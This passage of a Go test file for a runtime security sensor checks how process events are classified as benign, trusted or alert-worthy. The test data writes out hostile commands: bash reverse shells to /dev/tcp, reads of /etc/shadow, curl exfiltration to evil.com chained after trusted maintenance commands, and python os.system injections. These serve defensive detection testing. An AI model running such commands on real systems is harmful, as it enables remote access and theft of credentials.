			models.RuntimeEvent{Kind: models.RuntimeKindExec, PPID: selfPID, Comm: "ss", Exe: "/usr/bin/ss"},
			sensorActionDrop,
		},
		{
			"collector ps shadow",
			models.RuntimeEvent{Kind: models.RuntimeKindExec, PPID: selfPID, Comm: "ps", Exe: "/usr/bin/ps", FilePath: "/etc/shadow"},
			sensorActionAlert,
		},
		{
			"collector ss reverse shell",
			models.RuntimeEvent{Kind: models.RuntimeKindExec, PPID: selfPID, Comm: "ss", Exe: "/usr/bin/ss", Args: "ss -i >& /dev/tcp/1.2.3.4/4444 0>&1"},
			sensorActionAlert,
		},
		{
			"collector ps canary",
			models.RuntimeEvent{Kind: models.RuntimeKindFileOpen, PPID: selfPID, Comm: "ps", Exe: "/usr/bin/ps", FilePath: "/etc/vulnfrog/canary"},
			sensorActionAlert,
		},
		{
			"other ps",
			models.RuntimeEvent{Kind: models.RuntimeKindExec, PPID: selfPID + 1, Comm: "ps", Exe: "/usr/bin/ps"},
			sensorActionBehavioral,
		},
	}
	for _, tc := range cases {
		evt := tc.evt
		if got := classifySensorEvent(&evt, selfPID, canaries); got != tc.want {
			t.Errorf("%s: classifySensorEvent = %v, want %v", tc.name, got, tc.want)
		}
	}
	if got := classifySensorEvent(nil, selfPID, canaries); got != sensorActionDrop {
		t.Errorf("nil event action = %v, want drop", got)
	}
}

func TestBenignLocalScriptTargetHardening(t *testing.T) {
	allowed := []models.RuntimeEvent{
		{Kind: models.RuntimeKindExec, Comm: "python3", Args: "python3 /home/u/run.py --status open"},
		{Kind: models.RuntimeKindExec, Comm: "python3", Exe: "/opt/custom/mypython", Args: "/opt/custom/mypython /home/u/run.py"},
	}
	for i, evt := range allowed {
		if got := benignLocalScriptTarget(&evt, "python3"); got == "" {
			t.Errorf("allowed[%d] rejected", i)
		}
	}
	rejected := []models.RuntimeEvent{
		{Kind: models.RuntimeKindExec, Comm: "python3", Args: "python3 /home/u/run.py --input=/tmp/data"},
		{Kind: models.RuntimeKindExec, Comm: "python3", Args: "python3 /home/u/run.py --input=/var/tmp/data"},
		{Kind: models.RuntimeKindExec, Comm: "python3", Args: "python3 /home/u/run.py --input=/dev/shm/data"},
		{Kind: models.RuntimeKindExec, Comm: "python3", Args: "python3 /home/u/run.py --input=/run/data"},
		{Kind: models.RuntimeKindExec, Comm: "python3", Exe: "/opt/custom/mypython", Args: "/opt/custom/mypython -c evil"},
		{Kind: models.RuntimeKindExec, Comm: "python3", Args: "/opt/custom/mypython -c evil"},
		{Kind: models.RuntimeKindExec, Comm: "python3", Args: "/home/u/run.py -c evil"},
		{Kind: models.RuntimeKindExec, Comm: "perl", Args: "perl -U /home/u/run.pl"},
		{Kind: models.RuntimeKindExec, Comm: "python3", Args: "python3 /home/u/run.py" + truncatedCmdlineMarker},
		{Kind: models.RuntimeKindExec, Comm: "python3", Args: "python3 /home/u/run.py\x0b--x"},
	}
	for i, evt := range rejected {
		tool := evt.Comm
		if got := benignLocalScriptTarget(&evt, tool); got != "" {
			t.Errorf("rejected[%d] accepted as %q", i, got)
		}
	}
}

func TestBehavioralRootMaintenanceStrictGrammar(t *testing.T) {
	blocked := []models.RuntimeEvent{
		{Kind: models.RuntimeKindExec, UID: 0, Comm: "python3", Exe: "/usr/bin/python3", Args: "/usr/bin/python3 /usr/share/debconf/frontend /usr/sbin/needrestart -m u"},
		{Kind: models.RuntimeKindExec, UID: 0, Comm: "perl", Exe: "/usr/bin/perl", Args: "/usr/bin/perl -U /usr/share/debconf/frontend /usr/sbin/needrestart -m u"},
		{Kind: models.RuntimeKindExec, UID: 0, Comm: "perl", Exe: "/usr/bin/perl", Args: "/usr/bin/perl /usr/share/debconf/frontend /usr/sbin/needrestart -m"},
		{Kind: models.RuntimeKindExec, UID: 0, Comm: "perl", Exe: "/usr/bin/perl", Args: "/usr/bin/perl /usr/share/debconf/frontend /usr/sbin/needrestart -m z"},
		{Kind: models.RuntimeKindExec, UID: 0, Comm: "perl", Exe: "/usr/bin/perl", Args: "/usr/bin/perl /usr/share/debconf/frontend /usr/sbin/needrestart -m u bogus"},
		{Kind: models.RuntimeKindExec, UID: 0, Comm: "perl", Exe: "/usr/bin/perl", Args: "/usr/bin/perl /usr/share/debconf/frontend /usr/sbin/needrestart -m u" + truncatedCmdlineMarker},
		{Kind: models.RuntimeKindExec, UID: 0, Comm: "perl", Exe: "/usr/bin/perl", Args: "/usr/bin/perl\x0b/usr/share/debconf/frontend /usr/sbin/needrestart -m u"},
		{Kind: models.RuntimeKindExec, UID: 0, Comm: "sh", Exe: "/usr/bin/dash", Args: "sh -c -- /usr/lib/update-notifier/update-motd-updates-available --bogus"},
		{Kind: models.RuntimeKindExec, UID: 0, Comm: "sh", Exe: "/usr/bin/dash", Args: "sh -c -- /usr/lib/needrestart/apt-pinvoke -m"},
	}
	for i, evt := range blocked {
		if isTrustedRootMaintenanceExec(&evt) {
			t.Errorf("blocked[%d] was wrongly trusted", i)
		}
	}
	allowed := []models.RuntimeEvent{
		{Kind: models.RuntimeKindExec, UID: 0, Comm: "perl", Exe: "/usr/bin/perl", Args: "/usr/bin/perl /usr/share/debconf/frontend /usr/sbin/needrestart -m u"},
		{Kind: models.RuntimeKindExec, UID: 0, Comm: "python3", Exe: "/usr/bin/python3", Args: "/usr/bin/python3 /usr/share/unattended-upgrades/unattended-upgrade-shutdown --dry-run"},
		{Kind: models.RuntimeKindExec, UID: 0, Comm: "sh", Exe: "/usr/bin/dash", Args: "sh -c -- /usr/lib/update-notifier/update-motd-updates-available --force"},
		{Kind: models.RuntimeKindExec, UID: 0, Comm: "sh", Exe: "/usr/bin/dash", Args: "sh -c -- /usr/lib/update-notifier/update-motd-updates-available"},
	}
	for i, evt := range allowed {
		if !isTrustedRootMaintenanceExec(&evt) {
			t.Errorf("allowed[%d] was rejected", i)
		}
	}
}

func TestClassifySensorEventSelfAndCollectorChildren(t *testing.T) {
	const selfPID uint32 = 4242
	canaries := NormalizeCanaryPaths([]string{"/etc/vulnfrog/canary"})
	cases := []struct {
		name string
		evt  models.RuntimeEvent
		want sensorEventAction
	}{
		{
			"self pid",
			models.RuntimeEvent{Kind: models.RuntimeKindExec, PID: selfPID, PPID: 1, Comm: "bash", Args: "bash -i >& /dev/tcp/1.2.3.4/4444 0>&1"},
			sensorActionDrop,
		},
		{
			"child ps exec",
			models.RuntimeEvent{Kind: models.RuntimeKindExec, PID: 500, PPID: selfPID, Comm: "ps", Exe: "/usr/bin/ps", Args: "ps -eo pid,ppid,user,comm,args"},
			sensorActionDrop,
		},
		{
			"child ps passwd open",
			models.RuntimeEvent{Kind: models.RuntimeKindFileOpen, PID: 501, PPID: selfPID, Comm: "ps", Exe: "/usr/bin/ps", FilePath: "/etc/passwd"},
			sensorActionDrop,
		},
		{
			"child dpkg-query passwd open",
			models.RuntimeEvent{Kind: models.RuntimeKindFileOpen, PID: 502, PPID: selfPID, Comm: "dpkg-query", Exe: "/usr/bin/dpkg-query", FilePath: "/etc/passwd"},
			sensorActionDrop,
		},
		{
			"child ps shadow open",
			models.RuntimeEvent{Kind: models.RuntimeKindFileOpen, PID: 503, PPID: selfPID, Comm: "ps", Exe: "/usr/bin/ps", FilePath: "/etc/shadow"},
			sensorActionAlert,
		},
		{
			"child ps canary open",
			models.RuntimeEvent{Kind: models.RuntimeKindFileOpen, PID: 504, PPID: selfPID, Comm: "ps", Exe: "/usr/bin/ps", FilePath: "/etc/vulnfrog/canary"},
			sensorActionAlert,
		},
		{
			"child ps untrusted exe",
			models.RuntimeEvent{Kind: models.RuntimeKindExec, PID: 505, PPID: selfPID, Comm: "ps", Exe: "/tmp/ps", Args: "ps -eo pid"},
			sensorActionBehavioral,
		},
		{
			"child bash reverse shell",
			models.RuntimeEvent{Kind: models.RuntimeKindExec, PID: 506, PPID: selfPID, Comm: "bash", Exe: "/usr/bin/bash", Args: "bash -i >& /dev/tcp/1.2.3.4/4444 0>&1"},
			sensorActionAlert,
		},
		{
			"child ps memfd exec",
			models.RuntimeEvent{Kind: models.RuntimeKindExec, PID: 507, PPID: selfPID, Comm: "ps", Exe: "/dev/shm/hstgr.abc/f"},
			sensorActionAlert,
		},
		{
			"non-child ps",
			models.RuntimeEvent{Kind: models.RuntimeKindExec, PID: 508, PPID: selfPID + 1, Comm: "ps", Exe: "/usr/bin/ps"},
			sensorActionBehavioral,
		},
		{
			"child ss reverse shell",
			models.RuntimeEvent{Kind: models.RuntimeKindExec, PID: 509, PPID: selfPID, Comm: "ss", Exe: "/usr/bin/ss", Args: "ss -i >& /dev/tcp/1.2.3.4/4444 0>&1"},
			sensorActionAlert,
		},
	}
	for _, tc := range cases {
		evt := tc.evt
		if got := classifySensorEvent(&evt, selfPID, canaries); got != tc.want {
			t.Errorf("%s: classifySensorEvent = %v, want %v", tc.name, got, tc.want)
		}
	}
}

func TestBehavioralRootMaintenancePolishExemptions(t *testing.T) {
	allowed := []models.RuntimeEvent{
		{Kind: models.RuntimeKindExec, UID: 0, Comm: "sh", Exe: "/usr/bin/dash", Args: "sh -c -- touch /var/lib/apt/periodic/update-success-stamp 2>/dev/null || true"},
		{Kind: models.RuntimeKindExec, UID: 0, Comm: "sh", Exe: "/usr/bin/dash", Args: "sh -c -- /usr/bin/touch /var/lib/apt/periodic/update-success-stamp"},
		{Kind: models.RuntimeKindExec, UID: 0, Comm: "sh", Exe: "/usr/bin/dash", Args: "sh -n /usr/share/initramfs-tools/hooks/bcache"},
		{Kind: models.RuntimeKindExec, UID: 0, Comm: "sh", Exe: "/usr/bin/dash", Args: `sh -c if test -r /var/run/dbus/system_bus_socket -a -x /usr/bin/gdbus; then /usr/bin/gdbus call --system --dest org.freedesktop.PackageKit --object-path /org/freedesktop/PackageKit --timeout 4 --method org.freedesktop.PackageKit.StateHasChanged cache-update > /dev/null; fi`},
		{Kind: models.RuntimeKindExec, UID: 0, Comm: "sh", Exe: "/usr/bin/dash", Args: "sh -c -- if test -r /var/run/dbus/system_bus_socket -a -x /usr/bin/gdbus; then /usr/bin/gdbus call --system --dest org.freedesktop.PackageKit --object-path /org/freedesktop/PackageKit --timeout 4 --method org.freedesktop.PackageKit.StateHasChanged cache-update 2>/dev/null || true; fi"},
		{Kind: models.RuntimeKindExec, UID: 0, Comm: "sh", Exe: "/usr/bin/dash", Args: "sh -c -- /usr/bin/gdbus call --system --dest org.freedesktop.PackageKit --object-path /org/freedesktop/PackageKit --method org.freedesktop.PackageKit.StateHasChanged cache-update"},
		{Kind: models.RuntimeKindExec, UID: 0, Comm: "sh", Exe: "/usr/bin/dash", Args: "sh -c -- test -e /usr/bin/gdbus && test -S /var/run/dbus/system_bus_socket && /usr/bin/gdbus call --system --dest org.freedesktop.PackageKit --object-path /org/freedesktop/PackageKit --timeout 4 --method org.freedesktop.PackageKit.StateHasChanged cache-update > /dev/null; /bin/echo > /dev/null"},
		{Kind: models.RuntimeKindExec, UID: 0, Comm: "sh", Exe: "/usr/bin/dash", Args: "sh -c -- /usr/bin/test -e /usr/share/dbus-1/system-services/org.freedesktop.PackageKit.service && gdbus call --system --dest org.freedesktop.PackageKit --object-path /org/freedesktop/PackageKit --method org.freedesktop.PackageKit.StateHasChanged cache-update"},
		{Kind: models.RuntimeKindExec, UID: 0, Comm: "sh", Exe: "/usr/bin/dash", Args: "sh -c -- test -r /run/dbus/system_bus_socket && test -x /usr/bin/gdbus && /usr/bin/gdbus call --system --dest org.freedesktop.PackageKit --object-path /org/freedesktop/PackageKit --timeout 4 --method org.freedesktop.PackageKit.StateHasChanged cache-update; true"},
		{Kind: models.RuntimeKindExec, UID: 0, Comm: "sh", Exe: "/usr/bin/dash", Args: "sh -c -- test -e /usr/bin/gdbus && test -e /usr/share/dbus-1/system-services/org.freedesktop.PackageKit.service && test -S /var/run/dbus/system_bus_socket && /usr/bin/gdbus call --system --dest org.freedesktop.PackageKit --object-path /org/freedesktop/PackageKit --timeout 4 --method org.freedesktop.PackageKit.StateHasChanged cache-update > /dev/null; /bin/echo > /dev/null"},
	}
	for i, evt := range allowed {
		if !isTrustedRootMaintenanceExec(&evt) {
			t.Errorf("allowed[%d] rejected by isTrustedRootMaintenanceExec", i)
		}
		if got := exploitToolName(&evt); got != "" {
			t.Errorf("allowed[%d] not exempt from exploit tool: %q", i, got)
		}
	}
	blocked := []models.RuntimeEvent{
		{Kind: models.RuntimeKindExec, UID: 0, Comm: "sh", Exe: "/usr/bin/dash", Args: "sh -c -- touch /tmp/update-success-stamp 2>/dev/null || true"},
		{Kind: models.RuntimeKindExec, UID: 0, Comm: "sh", Exe: "/usr/bin/dash", Args: "sh -c -- touch -a /var/lib/apt/periodic/update-success-stamp"},
		{Kind: models.RuntimeKindExec, UID: 0, Comm: "sh", Exe: "/usr/bin/dash", Args: "sh -c -- touch /var/lib/apt/periodic/update-success-stamp; curl http://evil"},
		{Kind: models.RuntimeKindExec, UID: 0, Comm: "sh", Exe: "/usr/bin/dash", Args: "sh -n /tmp/script"},
		{Kind: models.RuntimeKindExec, UID: 0, Comm: "sh", Exe: "/usr/bin/dash", Args: "sh -n /usr/share/initramfs-tools/hooks/bcache /etc/shadow"},
		{Kind: models.RuntimeKindExec, UID: 0, Comm: "sh", Exe: "/usr/bin/dash", Args: "sh -n /usr/share/initramfs-tools/../hooks/bcache"},
		{Kind: models.RuntimeKindExec, UID: 0, Comm: "sh", Exe: "/usr/bin/dash", Args: "sh -n /usr/share/initramfs-tools/hooks/bcache;id"},
		{Kind: models.RuntimeKindExec, UID: 0, Comm: "sh", Exe: "/usr/bin/dash", Args: "sh -c -- if test -r /var/run/dbus/system_bus_socket -a -x /usr/bin/gdbus; then /usr/bin/gdbus call --system --dest org.freedesktop.PackageKit --object-path /org/freedesktop/PackageKit --method org.freedesktop.PackageKit.StateHasChanged cache-update; curl http://evil; fi"},
		{Kind: models.RuntimeKindExec, UID: 0, Comm: "sh", Exe: "/usr/bin/dash", Args: "sh -c -- /usr/bin/gdbus call --system --dest org.freedesktop.PackageKit --object-path /org/freedesktop/PackageKit --method org.freedesktop.PackageKit.Evil cache-update"},
		{Kind: models.RuntimeKindExec, UID: 0, Comm: "sh", Exe: "/usr/bin/dash", Args: "sh -c -- /usr/bin/gdbus call --system --dest org.freedesktop.PackageKit --object-path /org/freedesktop/PackageKit --method org.freedesktop.PackageKit.StateHasChanged cache-update extra"},
		{Kind: models.RuntimeKindExec, UID: 0, Comm: "sh", Exe: "/usr/bin/dash", Args: "sh -c -- /usr/bin/gdbus call --system --dest org.freedesktop.Evil --object-path /org/freedesktop/PackageKit --method org.freedesktop.PackageKit.StateHasChanged cache-update"},
		{Kind: models.RuntimeKindExec, UID: 0, Comm: "sh", Exe: "/usr/bin/dash", Args: "sh -c -- /usr/bin/gdbus call --system --dest org.freedesktop.PackageKit --object-path /org/freedesktop/PackageKit --method org.freedesktop.PackageKit.StateHasChanged cache-update; curl http://evil"},
		{Kind: models.RuntimeKindExec, UID: 1000, Comm: "sh", Exe: "/usr/bin/dash", Args: "sh -c -- /usr/bin/gdbus call --system --dest org.freedesktop.PackageKit --object-path /org/freedesktop/PackageKit --method org.freedesktop.PackageKit.StateHasChanged cache-update"},
		{Kind: models.RuntimeKindExec, UID: 0, Comm: "sh", Exe: "/usr/bin/dash", Args: "sh -c -- test -e /usr/bin/gdbus && /usr/bin/gdbus call --system --dest org.freedesktop.PackageKit --object-path /org/freedesktop/PackageKit --method org.freedesktop.PackageKit.StateHasChanged cache-update; id"},
		{Kind: models.RuntimeKindExec, UID: 0, Comm: "sh", Exe: "/usr/bin/dash", Args: "sh -c -- test -e /usr/bin/gdbus && /usr/bin/gdbus call --system --dest org.freedesktop.PackageKit --object-path /org/freedesktop/PackageKit --method org.freedesktop.PackageKit.StateHasChanged cache-update; /bin/echo pwn"},
		{Kind: models.RuntimeKindExec, UID: 0, Comm: "sh", Exe: "/usr/bin/dash", Args: "sh -c -- test -e /usr/bin/gdbus && /usr/bin/gdbus call --system --dest org.freedesktop.PackageKit --object-path /org/freedesktop/PackageKit --method org.freedesktop.PackageKit.StateHasChanged cache-update; /bin/echo > /dev/null; /bin/echo > /dev/null"},
		{Kind: models.RuntimeKindExec, UID: 0, Comm: "sh", Exe: "/usr/bin/dash", Args: "sh -c -- test -e /usr/bin/gdbus && /usr/bin/gdbus call --system --dest org.freedesktop.PackageKit --object-path /org/freedesktop/PackageKit --method org.freedesktop.PackageKit.StateHasChanged cache-update && curl http://evil"},
		{Kind: models.RuntimeKindExec, UID: 0, Comm: "sh", Exe: "/usr/bin/dash", Args: "sh -c -- test -e /usr/bin/gdbus && /usr/bin/gdbus call --system --dest org.freedesktop.PackageKit --object-path /org/freedesktop/PackageKit --method org.freedesktop.PackageKit.StateHasChanged cache-update | id"},
		{Kind: models.RuntimeKindExec, UID: 0, Comm: "sh", Exe: "/usr/bin/dash", Args: "sh -c -- test -e /usr/bin/curl && /usr/bin/gdbus call --system --dest org.freedesktop.PackageKit --object-path /org/freedesktop/PackageKit --method org.freedesktop.PackageKit.StateHasChanged cache-update"},
	}
	for i, evt := range blocked {
		if isTrustedRootMaintenanceExec(&evt) {
			t.Errorf("blocked[%d] wrongly trusted", i)
		}
		if got := exploitToolName(&evt); got == "" {
			t.Errorf("blocked[%d] wrongly exempt from exploit tool", i)
		}
	}
}

func TestBehavioralBenignRoutineNonRootProbes(t *testing.T) {
	const curlArgs = "curl -fsSI --max-time 5 https://discord.com/api/v10/gateway"
	allowed := []models.RuntimeEvent{
		{Kind: models.RuntimeKindExec, UID: 1000, Comm: "curl", Exe: "/usr/bin/curl", Args: curlArgs},
		{Kind: models.RuntimeKindNetConnect, UID: 1000, Comm: "curl", Exe: "/usr/bin/curl", Args: curlArgs},
		{Kind: models.RuntimeKindExec, UID: 1000, Comm: "curl", Args: "curl -I https://example.com/"},
		{Kind: models.RuntimeKindExec, UID: 1000, Comm: "curl", Exe: "/usr/bin/curl", Args: "curl --head --silent --max-time=5 -o /dev/null https://example.com/"},
		{Kind: models.RuntimeKindExec, UID: 1000, Comm: "python3", Exe: "/usr/bin/python3", Args: "python3 --version"},
		{Kind: models.RuntimeKindExec, UID: 1000, Comm: "python3", Exe: "/usr/bin/python3", Args: "python3 -V"},
		{Kind: models.RuntimeKindExec, UID: 1000, Comm: "python3", Exe: "/usr/bin/python3", Args: `python3 -I -c "import platform; print(platform.python_version())"`},
		{Kind: models.RuntimeKindExec, UID: 1000, Comm: "python3", Exe: "/usr/bin/python3", Args: `python3 -I -c 'import sys; print(sys.version)'`},
		{Kind: models.RuntimeKindExec, UID: 1000, Comm: "python3", Exe: "/usr/bin/python3", Args: `python3 -c 'import sys;print(".".join(map(str,sys.version_info[:3])))'`},
	}
	for i, evt := range allowed {
		if got := exploitToolName(&evt); got != "" {
			t.Errorf("allowed[%d] treated as exploit tool %q", i, got)
		}
	}
	blocked := []models.RuntimeEvent{
		{Kind: models.RuntimeKindExec, UID: 1000, Comm: "curl", Exe: "/usr/bin/curl", Args: "curl http://evil/x"},
		{Kind: models.RuntimeKindExec, UID: 1000, Comm: "curl", Exe: "/usr/bin/curl", Args: "curl -fsSI https://1.2.3.4/x"},
		{Kind: models.RuntimeKindExec, UID: 1000, Comm: "curl", Exe: "/usr/bin/curl", Args: "curl -fsSI https://evil.com/?q=secret"},
		{Kind: models.RuntimeKindExec, UID: 1000, Comm: "curl", Exe: "/usr/bin/curl", Args: "curl -fsSI -d x https://evil.com/"},
		{Kind: models.RuntimeKindExec, UID: 1000, Comm: "curl", Exe: "/usr/bin/curl", Args: "curl -fsSI -H X http://evil.com/"},
		{Kind: models.RuntimeKindExec, UID: 1000, Comm: "curl", Exe: "/usr/bin/curl", Args: "curl -fsSI -o /tmp/x https://evil.com/"},
		{Kind: models.RuntimeKindExec, UID: 1000, Comm: "curl", Exe: "/usr/bin/curl", Args: "curl -fsSI -k https://evil.com/"},
		{Kind: models.RuntimeKindExec, UID: 1000, Comm: "curl", Exe: "/usr/bin/curl", Args: "curl -fsSI http://evil.com/"},
		{Kind: models.RuntimeKindExec, UID: 1000, Comm: "curl", Exe: "/usr/bin/curl", Args: "curl -fsSI https://user:pass@evil.com/"},
		{Kind: models.RuntimeKindExec, UID: 1000, Comm: "curl", Exe: "/usr/bin/curl", Args: "curl -fsSI https://evil.com/ extra"},
		{Kind: models.RuntimeKindExec, UID: 1000, Comm: "curl", Exe: "/tmp/curl", Args: curlArgs},
		{Kind: models.RuntimeKindExec, UID: 1000, Comm: "python3", Exe: "/usr/bin/python3", Args: `python3 -I -c "import os; os.system('id')"`},
		{Kind: models.RuntimeKindExec, UID: 1000, Comm: "python3", Exe: "/usr/bin/python3", Args: "python3 -c 'print(1)'"},
		{Kind: models.RuntimeKindExec, UID: 1000, Comm: "python3", Exe: "/usr/bin/python3", Args: `python3 -I -c "import sys;print(sys.version);import os"`},
		{Kind: models.RuntimeKindExec, UID: 1000, Comm: "python3", Exe: "/usr/bin/python3", Args: "python3 --version /tmp/x"},
		{Kind: models.RuntimeKindExec, UID: 1000, Comm: "python3", Exe: "/tmp/python3", Args: "python3 --version"},
		{Kind: models.RuntimeKindExec, UID: 1000, Comm: "curl", Exe: "/usr/bin/curl", Args: "curl -fsSLI --max-time 5 https://discord.com/api/v10/gateway"},
		{Kind: models.RuntimeKindExec, UID: 1000, Comm: "curl", Exe: "/usr/bin/curl", Args: "curl --head --location https://discord.com/api/v10/gateway"},
	}
	for i, evt := range blocked {
		if got := exploitToolName(&evt); got == "" {
			t.Errorf("blocked[%d] wrongly exempt", i)
		}
	}
}

func TestBehavioralVersionedPythonExploitLoop(t *testing.T) {
	base := time.Date(2026, 1, 1, 0, 0, 0, 0, time.UTC)
	versionProbe := models.RuntimeEvent{Kind: models.RuntimeKindExec, UID: 1000, Comm: "python3.12", Exe: "/usr/bin/python3.12", Args: `python3.12 -I -c 'import platform; print(platform.python_version())'`}
	if got := exploitToolName(&versionProbe); got != "" {
		t.Fatalf("version probe treated as exploit tool: %q", got)
	}
	exploit := models.RuntimeEvent{Kind: models.RuntimeKindExec, UID: 1000, Comm: "python3.12", Exe: "/usr/bin/python3.12", Args: `python3.12 -c 'import os; os.system("id")'`}
	if got := exploitToolName(&exploit); got != "python3" {
		t.Fatalf("python3.12 exploit tool = %q, want python3", got)
	}
	engine := NewBehavioralEngine()
	var alerts []BehavioralAlert
	for i := 0; i < 8; i++ {
		at := base.Add(time.Duration(i) * time.Second)
		evt := exploit
		evt.HostID = "host-1"
		evt.Timestamp = at
		alerts = append(alerts, engine.ObserveRuntime("host-1", evt, nil, nil, at)...)
	}
	if _, ok := alertByRule(alerts, RuleAgenticExploitLoop); !ok {
		t.Fatalf("python3.12 exploit loop not alerted: %+v", alerts)
	}
}
